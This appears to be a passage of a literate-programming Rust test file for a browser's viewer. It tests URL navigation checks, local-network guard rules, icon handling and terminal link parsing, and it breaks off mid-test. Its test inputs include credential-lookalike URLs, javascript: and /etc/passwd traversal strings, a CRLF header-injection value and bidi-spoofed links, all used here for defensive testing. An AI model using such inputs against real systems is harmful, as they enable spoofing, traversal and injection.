# Viewer: tests

The tests of the viewer part (`viewer.md`), in the order of its sections:
pages first, then the terminal; the session's tests come last. They are the body of the `tests` module
inside `viewer`, so `super::*` is the viewer module.

```rust
use super::*;
```

## Pages: tests

These tests pin down what `viewer.md` says the browser itself refuses (D9,
D20), which hosts count as local, and that the content rules block exactly
what the local-network guard refuses (D60).

### Shorthands

`allow` asserts that `check` allows a navigation, and prints the navigation
when it doesn't.

```rust
fn allow(t: &str, typed: bool) {
    assert_eq!(check(t, typed), Decision::Allow, "{t} typed={typed}");
}
```

`refuse` asserts that `check` refuses a navigation for the reason `r`, and
prints the navigation when it doesn't.

```rust
fn refuse(t: &str, typed: bool, r: Reason) {
    assert_eq!(check(t, typed), Decision::Refuse(r), "{t} typed={typed}");
}
```

`local` judges a URL's host with `is_local_network`.

```rust
fn local(u: &str) -> bool {
    Url::parse(u).unwrap().host().is_some_and(|h| is_local_network(&h))
}
```

### Checking a navigation

Plain HTTP is allowed to the local machine and the local network, typed or
navigated to by a page, and refused to public sites either way (D9). HTTPS
is allowed everywhere, local addresses included: going to a local page is
allowed (D20). This fails if plain HTTP is refused on the local network, or
allowed to a public site.

```rust
#[test]
fn plain_http_only_to_the_local_network() {
    for t in [
        "http://localhost:5173/",
        "http://127.0.0.1:8000/",
        "http://[::1]:3000/",
        "http://192.168.1.1/",
        "http://127.0.0.2/",
        "http://router/",
        "http://printer.local/",
    ] {
        allow(t, true);
        allow(t, false);
    }
    for t in ["http://example.com/", "http://172.32.0.1/", "http://127.example.com/"] {
        refuse(t, true, Reason::PlainHttp);
        refuse(t, false, Reason::PlainHttp);
    }
    for t in ["https://example.com/", "https://localhost:8443/", "https://192.168.1.1/", "https://10.0.0.5/"] {
        allow(t, true);
        allow(t, false);
    }
}
```

A new document's address (W5) is made by the browser's New Markdown
alone: typed, dropped, or a page's own navigation to it is refused, in
any case. This fails if a page or the user can name one into a page.

```rust
#[test]
fn a_new_documents_address_is_never_a_navigation() {
    for t in ["mako-new:1", "MAKO-NEW:1", "mako-new:x", "mako-new://local/x"] {
        refuse(t, true, Reason::NewDocument);
        refuse(t, false, Reason::NewDocument);
    }
    allow("https://mako-new.example/", true);
}
```

URLs carrying credentials are refused typed or not, including the lookalike
form with only a name before the `@`, and on a local host over plain HTTP.
This fails if the credentials check goes, or is applied to typed addresses
only.

```rust
#[test]
fn credentials_are_refused_typed_or_not() {
    refuse("https://user:pw@example.com/", true, Reason::Credentials);
    refuse("https://bank.example@evil.example/", false, Reason::Credentials);
    refuse("http://user@localhost:8080/", false, Reason::Credentials);
}
```

A typed `javascript:` URL is refused, whatever its case; a page's own runs
in the page, so it is allowed. This fails if typed scripts are let through,
or if a page's `javascript:` link is refused.

```rust
#[test]
fn a_typed_javascript_url_is_refused() {
    refuse("javascript:alert(1)", true, Reason::Script);
    refuse("JavaScript:alert(1)", true, Reason::Script);
    allow("javascript:alert(1)", false);
}
```

Text that is not a URL, the empty string included, is refused as
unparseable. This fails if a target that doesn't parse is allowed or given
another reason.

```rust
#[test]
fn garbage_is_refused() {
    refuse("not a url", true, Reason::Unparseable);
    refuse("", false, Reason::Unparseable);
}
```

What WebKit refuses by itself is left to it (D20), and a typed `file:` URL
opens: the check allows these, so that no code here repeats WebKit. This
fails if a refusal of WebKit's is added back here.

```rust
#[test]
fn what_webkit_refuses_is_left_to_it() {
    for t in [
        "file:///etc/passwd",
        "data:text/html,<h1>hi</h1>",
        "mailto:a@example.com",
        "about:blank",
        "about:srcdoc",
    ] {
        allow(t, false);
    }
    allow("file:///home/me/page.html", true);
}
```

### Which hosts are local

Every local form counts: loopback in its forms, the private, link-local,
unspecified and carrier-grade NAT ranges, IPv4-mapped local addresses,
unique-local and link-local IPv6, single-label names, and each local suffix,
in odd case and with a trailing dot. This fails if any local form is lost.

```rust
#[test]
fn local_network_in_every_form_is_local() {
    for t in [
        "https://localhost/",
        "https://LOCALHOST.:8443/",
        "https://127.0.0.2/",
        "https://[::1]/",
        "https://[::ffff:127.0.0.1]:8443/",
        "https://[::ffff:192.168.1.1]/",
        "https://[::]:8443/",
        "https://0.0.0.0:8080/",
        "https://10.0.0.5/",
        "https://172.16.0.1/",
        "https://172.31.255.255/",
        "https://192.168.1.1/",
        "https://169.254.1.1/",
        "https://100.64.0.1/",
        "https://100.127.255.1/",
        "https://[fd00::1]/",
        "https://[fe80::1]/",
        "https://router/",
        "https://ROUTER./",
        "https://foo.localhost.:8443/",
        "https://printer.local./",
        "https://nas.lan/",
        "https://db.internal/",
        "https://box.home.arpa/",
    ] {
        assert!(local(t), "{t} should be local");
    }
}
```

Addresses just outside the local ranges, and names that only begin like
local ones, are public. This fails if a range is drawn too wide.

```rust
#[test]
fn addresses_next_to_local_ranges_are_public() {
    for t in [
        "https://172.32.0.1/",
        "https://100.63.255.1/",
        "https://100.128.0.1/",
        "https://8.64.0.1/",
        "https://[fc::1]/",
        "https://[::ffff:8.8.8.8]/",
        "https://127.example.com/",
        "https://10.cdn.example/",
        "https://localhost.example/",
    ] {
        assert!(!local(t), "{t} should be public");
    }
}
```

`is_loopback` is narrower: only `localhost`, `127.0.0.1` and `[::1]` and
its mapped form, in odd case and with a trailing dot. This fails if it
widens to the whole local machine, or loses one of those forms.

```rust
#[test]
fn loopback_is_the_usual_names_only() {
    let lb = |u: &str| is_loopback(&Url::parse(u).unwrap().host().unwrap());
    for t in ["http://localhost/", "http://LocalHost./", "http://127.0.0.1/", "http://[::1]/", "http://[::ffff:127.0.0.1]/"] {
        assert!(lb(t), "{t}");
    }
    for t in ["http://127.0.0.2/", "http://app.localhost/", "http://192.168.1.1/"] {
        assert!(!lb(t), "{t}");
    }
}
```

### The local-network guard's content rules

The `regex` crate is a dev-dependency, used to run the rules' patterns.

```rust
use regex::RegexBuilder;
```

#### A model of WebKit

The tests can't run WebKit, so they apply the rules with a small model of
how WebKit does. `matches` runs one of the rules' patterns, ignoring case
as WebKit does by default. Each pattern is compiled once and kept, since
the grid below runs every pattern thousands of times.

```rust
fn matches(pattern: &str, url: &str) -> bool {
    static BUILT: std::sync::Mutex<Vec<(String, regex::Regex)>> = std::sync::Mutex::new(Vec::new());
    let mut built = BUILT.lock().unwrap();
    if !built.iter().any(|(p, _)| p == pattern) {
        built.push((pattern.to_string(), RegexBuilder::new(pattern).case_insensitive(true).build().unwrap()));
    }
    built.iter().find(|(p, _)| p == pattern).unwrap().1.is_match(url)
}
```

`blocked` decides whether a load of `kind` that the page `top` makes from
`target` is blocked: `"image"`, standing for every subresource type, which
the same patterns cover, or `"document"`, a document in a child frame. It
goes through the rules in order, as WebKit does, skipping those whose
resource types don't include `kind`, whose URL filter doesn't match, or
whose `if-top-url` patterns don't match the top page. A `block` sets the
result and an `ignore-previous-rules` clears it.

```rust
fn blocked(kind: &str, target: &str, top: &str) -> bool {
    let mut blocked = false;
    for rule in rules() {
        let t = &rule["trigger"];
        let types: Vec<&str> = t["resource-type"].as_array().map_or(vec![], |a| a.iter().filter_map(|v| v.as_str()).collect());
        if !types.is_empty() && !types.contains(&kind) {
            continue;
        }
        if !matches(t["url-filter"].as_str().unwrap(), target) {
            continue;
        }
        if let Some(tops) = t["if-top-url"].as_array() {
            if !tops.iter().any(|p| matches(p.as_str().unwrap(), top)) {
                continue;
            }
        }
        match rule["action"]["type"].as_str().unwrap() {
            "block" => blocked = true,
            "ignore-previous-rules" => blocked = false,
            _ => {}
        }
    }
    blocked
}
```

#### What the guard refuses

`guard_refuses` is the guard as D20 states it, in Rust: a request is
refused when its host is on the local machine or the local network and the
top page is not a local app, that is, not an `http:` or `https:` page on a
local host. A `file:`, `data:` or `about:` page counts as public.

```rust
fn guard_refuses(target: &url::Url, top: &url::Url) -> bool {
    let local_app = matches!(top.scheme(), "http" | "https") && host_is_local(top);
    host_is_local(target) && !local_app
}
```

`host_is_local` is `is_local_network` on a parsed URL's host; a URL with no
host is not local.

```rust
fn host_is_local(url: &url::Url) -> bool {
    url.host().is_some_and(|h| is_local_network(&h))
}
```

#### Agreement over a wide grid

Every target is loaded from every top page. The tops are public pages, a
file page and a blank one, and local apps on loopback, on the LAN and on
local names.

```rust
const TOPS: &[&str] = &[
    "https://public.example/page",
    "https://other.public.example:8443/",
    "file:///home/me/page.html",
    "about:blank",
    "http://localhost:5173/",
    "http://127.0.0.1:8000/",
    "http://[::1]:3000/",
    "https://192.168.1.1/",
    "http://router/",
    "https://printer.local/",
    "https://[fd00::1]/",
];
```

The targets cover each scheme a subresource uses, loopback in every form,
each local range and suffix in odd case and with trailing dots, IPv6 in
every local range and in short and mapped forms, numeric IPv4 forms the
parser rewrites, names and addresses that only begin like local ones, and
credentials before public and local hosts.

```rust
const TARGETS: &[&str] = &[
    // Public, over each scheme.
    "https://cdn.example/x.png",
    "http://cdn.example/x.png",
    "wss://cdn.example/s",
    "ws://cdn.example/s",
    // Loopback, in every form.
    "https://localhost/x",
    "https://LocalHost.:8443/x",
    "http://localhost:5173/a.js",
    "ws://localhost:5173/hmr",
    "https://127.0.0.1/x",
    "https://127.1/x",
    "https://2130706433/x",
    "https://0x7f.0.0.1/x",
    "https://127.0.0.2/x",
    "https://[::1]/x",
    "wss://[::1]:3000/x",
    "https://[0:0:0:0:0:0:0:1]/x",
    "https://[::ffff:127.0.0.1]/x",
    // Local IPv6, and mapped local IPv4 in each range.
    "https://[::]/x",
    "https://[fc00::1]/x",
    "https://[fd12:3456::1]/x",
    "https://[fe80::1]/x",
    "https://[febf::1]/x",
    "https://[::ffff:192.168.1.1]/x",
    "https://[::ffff:10.0.0.1]/x",
    "https://[::ffff:172.20.0.1]/x",
    "https://[::ffff:169.254.1.1]/x",
    "https://[::ffff:100.64.0.1]/x",
    "https://[::ffff:0.0.0.0]/x",
    // Public IPv6 that begins like a local range.
    "https://[fc::1]/x",
    "https://[fe8::1]/x",
    "https://[fec0::1]/x",
    "https://[::ffff:8.8.8.8]/x",
    "https://[::ffff:172.32.0.1]/x",
    "https://[2001:db8::1]/x",
    // Local IPv4 and names.
    "https://10.0.0.1/x",
    "https://192.168.1.1/x",
    "https://192.168.1.1./x",
    "https://172.16.0.1/x",
    "https://172.31.255.255/x",
    "https://100.64.0.1/x",
    "https://100.127.0.1/x",
    "https://169.254.169.254/x",
    "https://0.0.0.0/x",
    "https://router/x",
    "https://router./x",
    "https://ROUTER:8080/x",
    "https://printer.local/x",
    "https://printer.LOCAL./x",
    "https://app.localhost/x",
    "https://nas.lan/x",
    "https://db.internal/x",
    "https://box.home.arpa/x",
    // Public names and addresses that begin like local ones.
    "https://172.32.0.1/x",
    "https://100.128.0.1/x",
    "https://127.example.com/x",
    "https://local.example/x",
    "https://localhost.example/x",
    "https://printer.local.example/x",
    // Credentials, before public and local hosts.
    "https://user:pw@cdn.example/x",
    "https://localhost:pw@cdn.example/x",
    "https://user@cdn.example/x",
    "https://user@localhost/x",
    "https://user:pw@192.168.1.1/x",
    "https://a@b@router/x",
    // Hosts in a path or query are not hosts.
    "https://cdn.example/localhost/x",
    "https://cdn.example/x?u=http://192.168.1.1/",
    // No host.
    "data:image/png;base64,AAAA",
    "blob:https://public.example/0f0e",
];
```

The rules block exactly what the guard refuses, over the whole grid, for a
subresource and for a framed document alike (a frame is judged as a
subresource). So the local-app exception must come after every block,
the frame blocks too. WebKit
hands the rules a URL in its standard form, so the model matches the rules
against the parsed URL's text (`[::ffff:127.0.0.1]` becomes
`[::ffff:7f00:1]`, `127.1` becomes `127.0.0.1`).

The first assertion is the control: the grid holds many requests of each
answer, so it can't pass by refusing everything or nothing. The second
fails on any pair where the rules block what the guard allows (a local app
cut off from its network or from framing a local page, or a public site
blocked), or let through what it refuses.

```rust
#[test]
fn the_rules_block_exactly_what_the_guard_refuses() {
    let (mut refused, mut allowed) = (0, 0);
    let mut mismatches = Vec::new();
    for &top in TOPS {
        let top_url = url::Url::parse(top).unwrap();
        for &target in TARGETS {
            let t = url::Url::parse(target).unwrap_or_else(|e| panic!("grid target {target} doesn't parse: {e}"));
            let want = guard_refuses(&t, &top_url);
            if want {
                refused += 1;
            } else {
                allowed += 1;
            }
            for kind in ["image", "document"] {
                if want != blocked(kind, t.as_str(), top_url.as_str()) {
                    mismatches.push(format!("{kind} {} from {top}: guard refuses={want}, rules block={}", t.as_str(), !want));
                }
            }
        }
    }
    assert!(refused > 100 && allowed > 100, "the grid is lopsided: {refused} refused, {allowed} allowed");
    assert!(mismatches.is_empty(), "rules and guard disagree in {} pairs:\n{}", mismatches.len(), mismatches.join("\n"));
}
```

#### Frames

The frame rule for each pattern is a block of child-frame documents only,
with the same URL filter as the subresource rule beside it, so a public page
can't frame a local one, and a top-level navigation to a local page is never
blocked. This fails if the frame rules go, or start blocking top-level
documents.

```rust
#[test]
fn frames_are_blocked_like_subresources_and_navigations_are_not() {
    let v = rules();
    let frames: Vec<&Value> = v.iter().filter(|r| r["trigger"]["resource-type"] == json!(["document"])).collect();
    let subs: Vec<&Value> = v.iter().filter(|r| r["trigger"]["resource-type"] == json!(SUBRESOURCE_TYPES)).collect();
    assert_eq!(frames.len(), subs.len());
    for (f, s) in frames.iter().zip(&subs) {
        assert_eq!(f["trigger"]["load-context"], json!(["child-frame"]));
        assert_eq!(f["trigger"]["url-filter"], s["trigger"]["url-filter"]);
        assert_eq!(f["action"]["type"], "block");
    }
}
```

#### The shape of the list

The JSON text handed to WebKit parses back to exactly the rule list. This
fails if `rules_json` stops being JSON, or writes something other than the
rules the other tests check.

```rust
#[test]
fn the_json_handed_to_webkit_is_the_rule_list() {
    let parsed: Value = serde_json::from_str(&rules_json()).expect("rules_json is JSON");
    assert_eq!(parsed, Value::Array(rules()));
}
```

No pattern uses alternation or counted repeats, which WebKit's rule regexes
don't support. This fails if a host pattern uses `|` or `{`.

```rust
#[test]
fn no_pattern_uses_alternation_or_counted_repeats() {
    for p in local_hosts() {
        assert!(!p.contains('|') && !p.contains('{'), "{p}");
    }
}
```

### A page's icon

Where a page's icon is asked for on macOS (D170): WebKit there asks for
no icon by itself, so the browser reads the page's `<link>` elements, each
as its `rel` and its `href` as the page resolved it, and chooses. These
tests were written before the code (M5 part 2 T8). `links` makes the
list from pairs.

```rust
fn links(pairs: &[(&str, &str)]) -> Vec<(String, String)> {
    pairs.iter().map(|(r, h)| (r.to_string(), h.to_string())).collect()
}
```

A link whose `rel` holds the word `icon` names the icon, whatever the
case and whatever other words are with it (`shortcut icon`, the old form);
the first such link wins, and links of other kinds are passed over,
`apple-touch-icon` among them (a word of its own, not `icon`). This fails
if a link that isn't an icon is taken, a later icon wins, or the old
form or another case is missed.

```rust
#[test]
fn the_first_link_whose_rel_has_the_word_icon_names_the_icon() {
    let page = "https://example.com/a/b?q=1";
    let chosen = |pairs: &[(&str, &str)]| icon_address(page, &links(pairs));
    assert_eq!(
        chosen(&[("stylesheet", "https://example.com/s.css"), ("icon", "https://example.com/i.png"), ("icon", "https://example.com/j.png")]),
        Some("https://example.com/i.png".to_string())
    );
    assert_eq!(chosen(&[("shortcut icon", "https://cdn.example/f.ico")]), Some("https://cdn.example/f.ico".to_string()));
    assert_eq!(chosen(&[("ICON", "https://example.com/i.png")]), Some("https://example.com/i.png".to_string()));
    assert_eq!(chosen(&[("  Shortcut\tIcon ", "https://example.com/i.png")]), Some("https://example.com/i.png".to_string()));
    assert_eq!(
        chosen(&[("apple-touch-icon", "https://example.com/t.png"), ("icons", "https://example.com/x.png")]),
        Some("https://example.com/favicon.ico".to_string()),
        "neither is the word icon"
    );
}
```

With no icon link, the icon is `/favicon.ico` at the page's own origin:
its scheme, host and port, none of its path or query. This fails if the
port is lost or the page's path is kept.

```rust
#[test]
fn with_no_icon_link_the_icon_is_favicon_ico_at_the_pages_origin() {
    assert_eq!(icon_address("https://example.com/a/b?q=1#f", &[]), Some("https://example.com/favicon.ico".to_string()));
    assert_eq!(icon_address("http://localhost:8080/x", &[]), Some("http://localhost:8080/favicon.ico".to_string()));
    assert_eq!(
        icon_address("https://public.test:8443/p", &links(&[("stylesheet", "https://public.test:8443/s.css")])),
        Some("https://public.test:8443/favicon.ico".to_string())
    );
}
```

A link's address is taken only if it is a web address (`http` or
`https`), and is resolved against the page if the page didn't resolve it;
one that isn't (a `data:` or `javascript:` address, an unreadable one, an
empty one) is passed over, for the next icon link or `/favicon.ico`. A
page that isn't a web page (a local file, `about:blank`, our own `app:`
pages, a `data:` page) has no icon. This fails if a link of another
scheme is taken, a relative one isn't resolved, or a page that isn't on
the web is given an icon.

```rust
#[test]
fn only_web_addresses_are_icons_and_only_web_pages_have_them() {
    let page = "https://example.com/a/b";
    let chosen = |pairs: &[(&str, &str)]| icon_address(page, &links(pairs));
    assert_eq!(
        chosen(&[("icon", "data:image/png;base64,AAAA"), ("icon", "javascript:1"), ("icon", ""), ("icon", "https://example.com/ok.png")]),
        Some("https://example.com/ok.png".to_string())
    );
    assert_eq!(chosen(&[("icon", "data:image/png;base64,AAAA")]), Some("https://example.com/favicon.ico".to_string()));
    assert_eq!(chosen(&[("icon", "i/x.png")]), Some("https://example.com/a/i/x.png".to_string()));
    for not_web in ["file:///home/u/p.html", "about:blank", "app://localhost/pane.html", "data:text/html,hi", "", "not an address"] {
        assert_eq!(icon_address(not_web, &links(&[("icon", "https://example.com/i.png")])), None, "{not_web}");
    }
}
```

On macOS a trusted page's icon is kept on disk by its address (D170), in
a file whose name `icon_file` gives: the same for the same address, in
every run, another for another address, and a plain file name whatever
the address holds. This fails if the name changes from run to run (a
kept icon would never be found again), two addresses share one, or the
name could leave the folder.

```rust
#[test]
fn a_kept_icons_file_is_named_by_its_address() {
    let a = icon_file("https://example.com/favicon.ico");
    assert_eq!(a, icon_file("https://example.com/favicon.ico"));
    assert_eq!(a, "e004381b1f611187.png", "the same name in every run: FNV-1a's 64 bits, in hex");
    assert_ne!(a, icon_file("https://example.com/favicon.icp"));
    for odd in ["https://e.com/../../etc/passwd", "https://e.com/a/b?c=/d", &"x".repeat(5000)] {
        let n = icon_file(odd);
        assert!(n.len() == 20 && n.ends_with(".png") && n[..16].chars().all(|c| c.is_ascii_hexdigit()), "{n}");
    }
}
```

### How a page sees the browser

On macOS the browser says what Safari says, with Safari's version, and a
version that isn't digits and dots gives no user agent at all.

```rust
#[test]
fn safari_user_agent_is_safaris() {
    assert_eq!(
        safari_user_agent("26.1").as_deref(),
        Some("Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/26.1 Safari/605.1.15")
    );
    assert!(safari_user_agent("26").is_some());
    assert!(safari_user_agent("26.0.1").is_some());
    for bad in ["", "26.", ".1", "26..1", "26.1 Evil/1", "26.1\r\nX: y", "v26", "２６"] {
        assert_eq!(safari_user_agent(bad), None, "{bad:?}");
    }
}
```

## The terminal: tests

### The messages

A terminal's messages parse, and sizes, extra fields, negative numbers and
other views' messages are dropped; `paste-selection` (D222) carries
nothing, and with a field is dropped too. Typed text and a paste have one limit,
`MAX_PASTE_BYTES` (VP-P8, ruled B: one 1 MiB text limit): typed text of
exactly the limit is kept and one byte more is dropped, and escapes in a
paste don't count against its size. This fails if typed text has a limit
of its own (M4's 64 KiB), if the limit is measured on the JSON rather
than the text, or if it is off by one.

```rust
#[test]
fn terminal_messages_are_a_closed_set_with_limits() {
    assert_eq!(parse_terminal(r#"{"type":"input","data":"ls\r"}"#), Some(TerminalMessage::Input { data: "ls\r".into() }));
    assert_eq!(parse_terminal(r#"{"type":"paste-selection"}"#), Some(TerminalMessage::PasteSelection {}));
    assert_eq!(parse_terminal(r#"{"type":"paste-selection","data":"x"}"#), None);
    assert_eq!(parse_terminal(r#"{"type":"resize","cols":80,"rows":24}"#), Some(TerminalMessage::Resize { cols: 80, rows: 24 }));
    assert_eq!(parse_terminal(r#"{"type":"resize","cols":0,"rows":24}"#), None);
    assert_eq!(parse_terminal(r#"{"type":"resize","cols":-1,"rows":24}"#), None);
    assert_eq!(parse_terminal(r#"{"type":"resize","cols":80,"rows":99999}"#), None);
    assert_eq!(parse_terminal(r#"{"type":"input","data":"x","extra":1}"#), None);
    let big = format!(r#"{{"type":"input","data":"{}"}}"#, "a".repeat(MAX_PASTE_BYTES + 1));
    assert_eq!(parse_terminal(&big), None, "typed text over the one limit");
    let typed = "a".repeat(MAX_PASTE_BYTES);
    let raw = format!(r#"{{"type":"input","data":"{typed}"}}"#);
    assert_eq!(parse_terminal(&raw), Some(TerminalMessage::Input { data: typed }), "typed text of exactly the limit");
    let escaped = format!(r#"{{"type":"input","data":"{}"}}"#, "\\u0001".repeat(MAX_PASTE_BYTES));
    assert!(parse_terminal(&escaped).is_some(), "escapes don't count against typed text's size");
    let escaped = format!(r#"{{"type":"paste","data":"{}","bracketed":false}}"#, "\\n".repeat(MAX_PASTE_BYTES / 2));
    assert!(parse_terminal(&escaped).is_some(), "escapes don't count against the paste's size");
    assert_eq!(parse_terminal(r#"{"type":"ack","bytes":4096}"#), Some(TerminalMessage::Ack { bytes: 4096 }));
    assert_eq!(parse_terminal(r#"{"type":"ack","bytes":-1}"#), None);
    assert_eq!(parse_terminal(r#"{"type":"back"}"#), None);
}
```

A terminal's link (D249) comes as `open-link` with its address, which
must be a string, with nothing else; it has the one text limit, so an
address of exactly `MAX_PASTE_BYTES` parses and one byte more is
dropped. This fails if the field becomes optional, takes another type,
or has no limit.

```rust
#[test]
fn a_terminal_link_message_carries_one_address_within_the_limit() {
    let open = |url: &str| Some(TerminalMessage::OpenLink { url: url.into() });
    assert_eq!(parse_terminal(r#"{"type":"open-link","url":"https://x.test/"}"#), open("https://x.test/"));
    assert_eq!(parse_terminal(r#"{"type":"open-asked","seq":3}"#), Some(TerminalMessage::OpenAsked { seq: 3 }));
    assert_eq!(parse_terminal(r#"{"type":"ask-dismissed","seq":3}"#), Some(TerminalMessage::AskDismissed { seq: 3 }));
    assert_eq!(parse_terminal(r#"{"type":"open-asked"}"#), None, "an answer names its question");
    assert_eq!(parse_terminal(r#"{"type":"open-asked","seq":3,"url":"https://x.test/"}"#), None, "and no address");
    assert_eq!(parse_terminal(r#"{"type":"open-asked","seq":-1}"#), None);
    let hover = parse_terminal(r#"{"type":"hover-link","url":"https://x.test/","n":7}"#);
    assert_eq!(hover, Some(TerminalMessage::HoverLink { url: "https://x.test/".into(), n: 7 }));
    let big = format!(r#"{{"type":"hover-link","url":"{}","n":1}}"#, "a".repeat(MAX_PASTE_BYTES + 1));
    assert_eq!(parse_terminal(&big), None, "a hovered address has the one text limit");
    for raw in [
        r#"{"type":"open-link"}"#,
        r#"{"type":"open-link","url":1}"#,
        r#"{"type":"open-link","url":null}"#,
        r#"{"type":"open-link","url":"https://x.test/","extra":1}"#,
    ] {
        assert_eq!(parse_terminal(raw), None, "{raw}");
    }
    let at = format!("https://x.test/{}", "a".repeat(MAX_PASTE_BYTES - "https://x.test/".len()));
    assert_eq!(parse_terminal(&format!(r#"{{"type":"open-link","url":"{at}"}}"#)), open(&at), "exactly the limit");
    let over = format!("{at}a");
    assert_eq!(parse_terminal(&format!(r#"{{"type":"open-link","url":"{over}"}}"#)), None, "one byte over");
}
```

Only `http://`, `https://` and `file://` addresses are a terminal's
links, in any letter case of the scheme; anything else opens nothing
(`javascript:`, `data:`, `mailto:`, a scheme with no `//`, which the
address field could read as a search, or a name with no scheme), nor
does one holding whitespace or a control character, which the address
field would read as a search or clean. This fails if a scheme is added
or dropped, the `//` stops being required, or whitespace passes.

```rust
#[test]
fn a_terminal_opens_only_web_and_file_links() {
    let link = |u: &str| terminal_link(u, Some("myhost")).ok();
    for url in ["https://x.test/a?b#c", "http://localhost:8080/", "file:///tmp/a.txt", "HTTPS://X.TEST/", "File:///tmp/"] {
        assert_eq!(link(url).as_deref(), Some(url), "{url}");
    }
    for url in [
        "javascript:alert(1)",
        "JavaScript://%0aalert(1)",
        "data:text/html,x",
        "mailto:a@x.test",
        "ftp://x.test/",
        "blob:https://x.test/1",
        "https:x.test",
        "https:bob@x.test",
        "x.test/a",
        "",
        "https://x.test/a b",
        "https://x.test/a\tb",
        "https://x.test/a\nb",
        "https://x.test/\u{7f}",
        " https://x.test/",
    ] {
        assert_eq!(link(url), None, "{url:?}");
    }
}
```

A `file://` link names a host, or none. No host, `localhost` and this
machine's own name (as `ls --hyperlink` writes it) are this machine,
and the link opens as the plain local address, `file:///` and the path,
query and all; any other host is refused, since GIO would open the same
path on this machine while the address's checks read it as remote.
Without a name of its own, only no host and `localhost` are local.
This fails if another host is opened, or the machine's own name isn't
made the plain local address.

```rust
#[test]
fn a_terminal_file_link_is_local_or_refused() {
    let link = |u: &str| terminal_link(u, Some("MyHost")).ok();
    assert_eq!(link("file:///tmp/a").as_deref(), Some("file:///tmp/a"));
    assert_eq!(link("file://localhost/tmp/a").as_deref(), Some("file:///tmp/a"));
    assert_eq!(link("FILE://LOCALHOST/tmp/a").as_deref(), Some("file:///tmp/a"));
    assert_eq!(link("file://myhost/tmp/a%20b?x#y").as_deref(), Some("file:///tmp/a%20b?x#y"));
    assert_eq!(link("file://myhost").as_deref(), Some("file:///"));
    for url in ["file://otherhost/tmp/a", "file://myhost.example/tmp/a", "file://127.0.0.1/tmp/a", "file://myhos/tmp"] {
        assert_eq!(link(url), None, "{url}");
    }
    assert_eq!(terminal_link("file://myhost/tmp/a", None).ok(), None, "no name of its own: only localhost is local");
    assert_eq!(terminal_link("file://localhost/tmp/a", None).ok().as_deref(), Some("file:///tmp/a"));
    assert_eq!(terminal_link("file://x/tmp/a", Some("")).ok(), None);
    for hidden in ["https://x.test/\u{202E}gnp.exe", "https://evil\u{2066}.test/", "https://x.test/\u{200F}", "https://x.test/#\u{061C}"] {
        assert_eq!(terminal_link(hidden, None).ok(), None, "a link holding a hidden or bidi character opens nothing: {hidden:?}");
    }
    if let Some(own) = own_host_name() {
        assert!(!own.is_empty(), "a name, when the machine has one, is never empty");
    }
}
```

A terminal's question says where its link leads by the address's
scheme, read as the URL parser reads it (`FILE:` is a file too), and
then shows the address as `link_display` does, a password masked.
Fails if a file's question reads as the network's, or the other way,
or the address shown isn't `link_display`'s.

```rust
#[test]
fn a_terminal_question_says_where_its_link_leads() {
    assert_eq!(link_question("FILE:///tmp/a"), "This link leads to a file on this computer:\nfile:///tmp/a");
    assert_eq!(
        link_question("http://u:pw@localhost:8080/x"),
        "This link leads to this computer or your local network:\nhttp://u:•••@localhost:8080/x"
    );
    assert_eq!(
        link_question("http://192.168.1.2/file:"),
        "This link leads to this computer or your local network:\nhttp://192.168.1.2/file:"
    );
}
```

What a terminal shows of a link, on hover and in its question
(`link_display`): the whole authority, scheme, user name, host and port,
never cut, with a password masked as `•••`; the rest (path, query,
fragment) cut in the middle past `LINK_REST_SHOWN` characters, by
characters, never inside one; and every control, hidden or bidi
character shown as its code (`⟨U+202E⟩`), wherever it is. The address
shown is the URL parser's: a host as the engine reads it. Fails if the
cut can reach the host, a password shows, or a bidi character is shown
raw.

```rust
#[test]
fn a_terminal_link_is_shown_whole_where_it_matters() {
    let host = format!("{}evil.test", "a.".repeat(115));
    let long = format!("https://{host}/{}", "p".repeat(400));
    let shown = link_display(&long);
    assert!(shown.starts_with(&format!("https://{host}/")), "the host is never cut: {shown}");
    assert!(shown.contains('…') && shown.chars().count() < host.len() + 8 + LINK_REST_SHOWN + 2, "{shown}");
    let shown = link_display("https://u:secret@x.test:8443/a");
    assert_eq!(shown, "https://u:•••@x.test:8443/a");
    assert!(!link_display("http://u:p%40ss@x.test/").contains("p%40ss"));
    assert_eq!(link_display("http://u:pw@x\u{202E}.test/"), "http://u:•••@x⟨U+202E⟩.test/", "masked when unparsed too");
    // Unparsed, everything from the first colon after `://` to the last
    // `@` is masked, wherever a `/`, `?` or `#` falls in it.
    assert_eq!(link_display("https://u:p#w@x\u{202E}.test/"), "https://u:•••@x⟨U+202E⟩.test/");
    assert_eq!(link_display("https://u:p/w@evil\u{202E}.test/"), "https://u:•••@evil⟨U+202E⟩.test/");
    assert_eq!(link_display("https://u:a@b:c@evil\u{202E}.test/x"), "https://u:•••@evil⟨U+202E⟩.test/x");
    // Parsed, as the parser reads it: a `#` ends the authority.
    assert!(!link_display("https://u:p#w@x.test/").contains("p#w@"));
    // A hidden character inside a password: masked, and the reason named.
    let hidden_pw = "https://u:p\u{202E}w@x.test/";
    assert_eq!(link_display(hidden_pw), "https://u:•••@x.test/");
    let why = |u: &str| terminal_link(u, None).err();
    assert_eq!(why(hidden_pw), Some(LinkRefused::Characters));
    assert!(LinkRefused::Characters.reason().contains("hidden or bidi"));
    assert_eq!(why("file://other/a"), Some(LinkRefused::OtherComputer));
    assert!(LinkRefused::OtherComputer.reason().contains("another computer"));
    assert_eq!(why("mailto:a@x.test"), Some(LinkRefused::NotWebOrFile));
    assert!(LinkRefused::NotWebOrFile.reason().contains("Only web and file"));
    for no_slashes in ["file:/tmp/x", "file:x", "https:x.test", "HTTP:x"] {
        assert_eq!(why(no_slashes), Some(LinkRefused::NoSlashes), "{no_slashes}");
    }
    assert!(LinkRefused::NoSlashes.reason().contains("no //"));
    assert_eq!(why("FILE://other/a b"), Some(LinkRefused::Characters), "the characters are checked first");
    assert_eq!(link_display("http://2130706433/x"), "http://127.0.0.1/x", "the host as the engine reads it");
    assert_eq!(link_display("https://evil\u{202E}tset.x/"), "https://evil⟨U+202E⟩tset.x/", "unparsed, shown escaped");
    let unparsed = format!("https://{host}\u{202E}/{}", "p".repeat(400));
    assert!(link_display(&unparsed).starts_with(&format!("https://{host}⟨U+202E⟩/")), "nor the host of one unparsed");
    for c in ['\u{202E}', '\u{2066}', '\u{2069}', '\u{200E}', '\u{200F}', '\u{061C}', '\u{7}'] {
        assert!(!link_display(&format!("https://x\u{1}.test/{c}")).contains(c), "{c:?}");
        let raw = format!("file:///a{c}b");
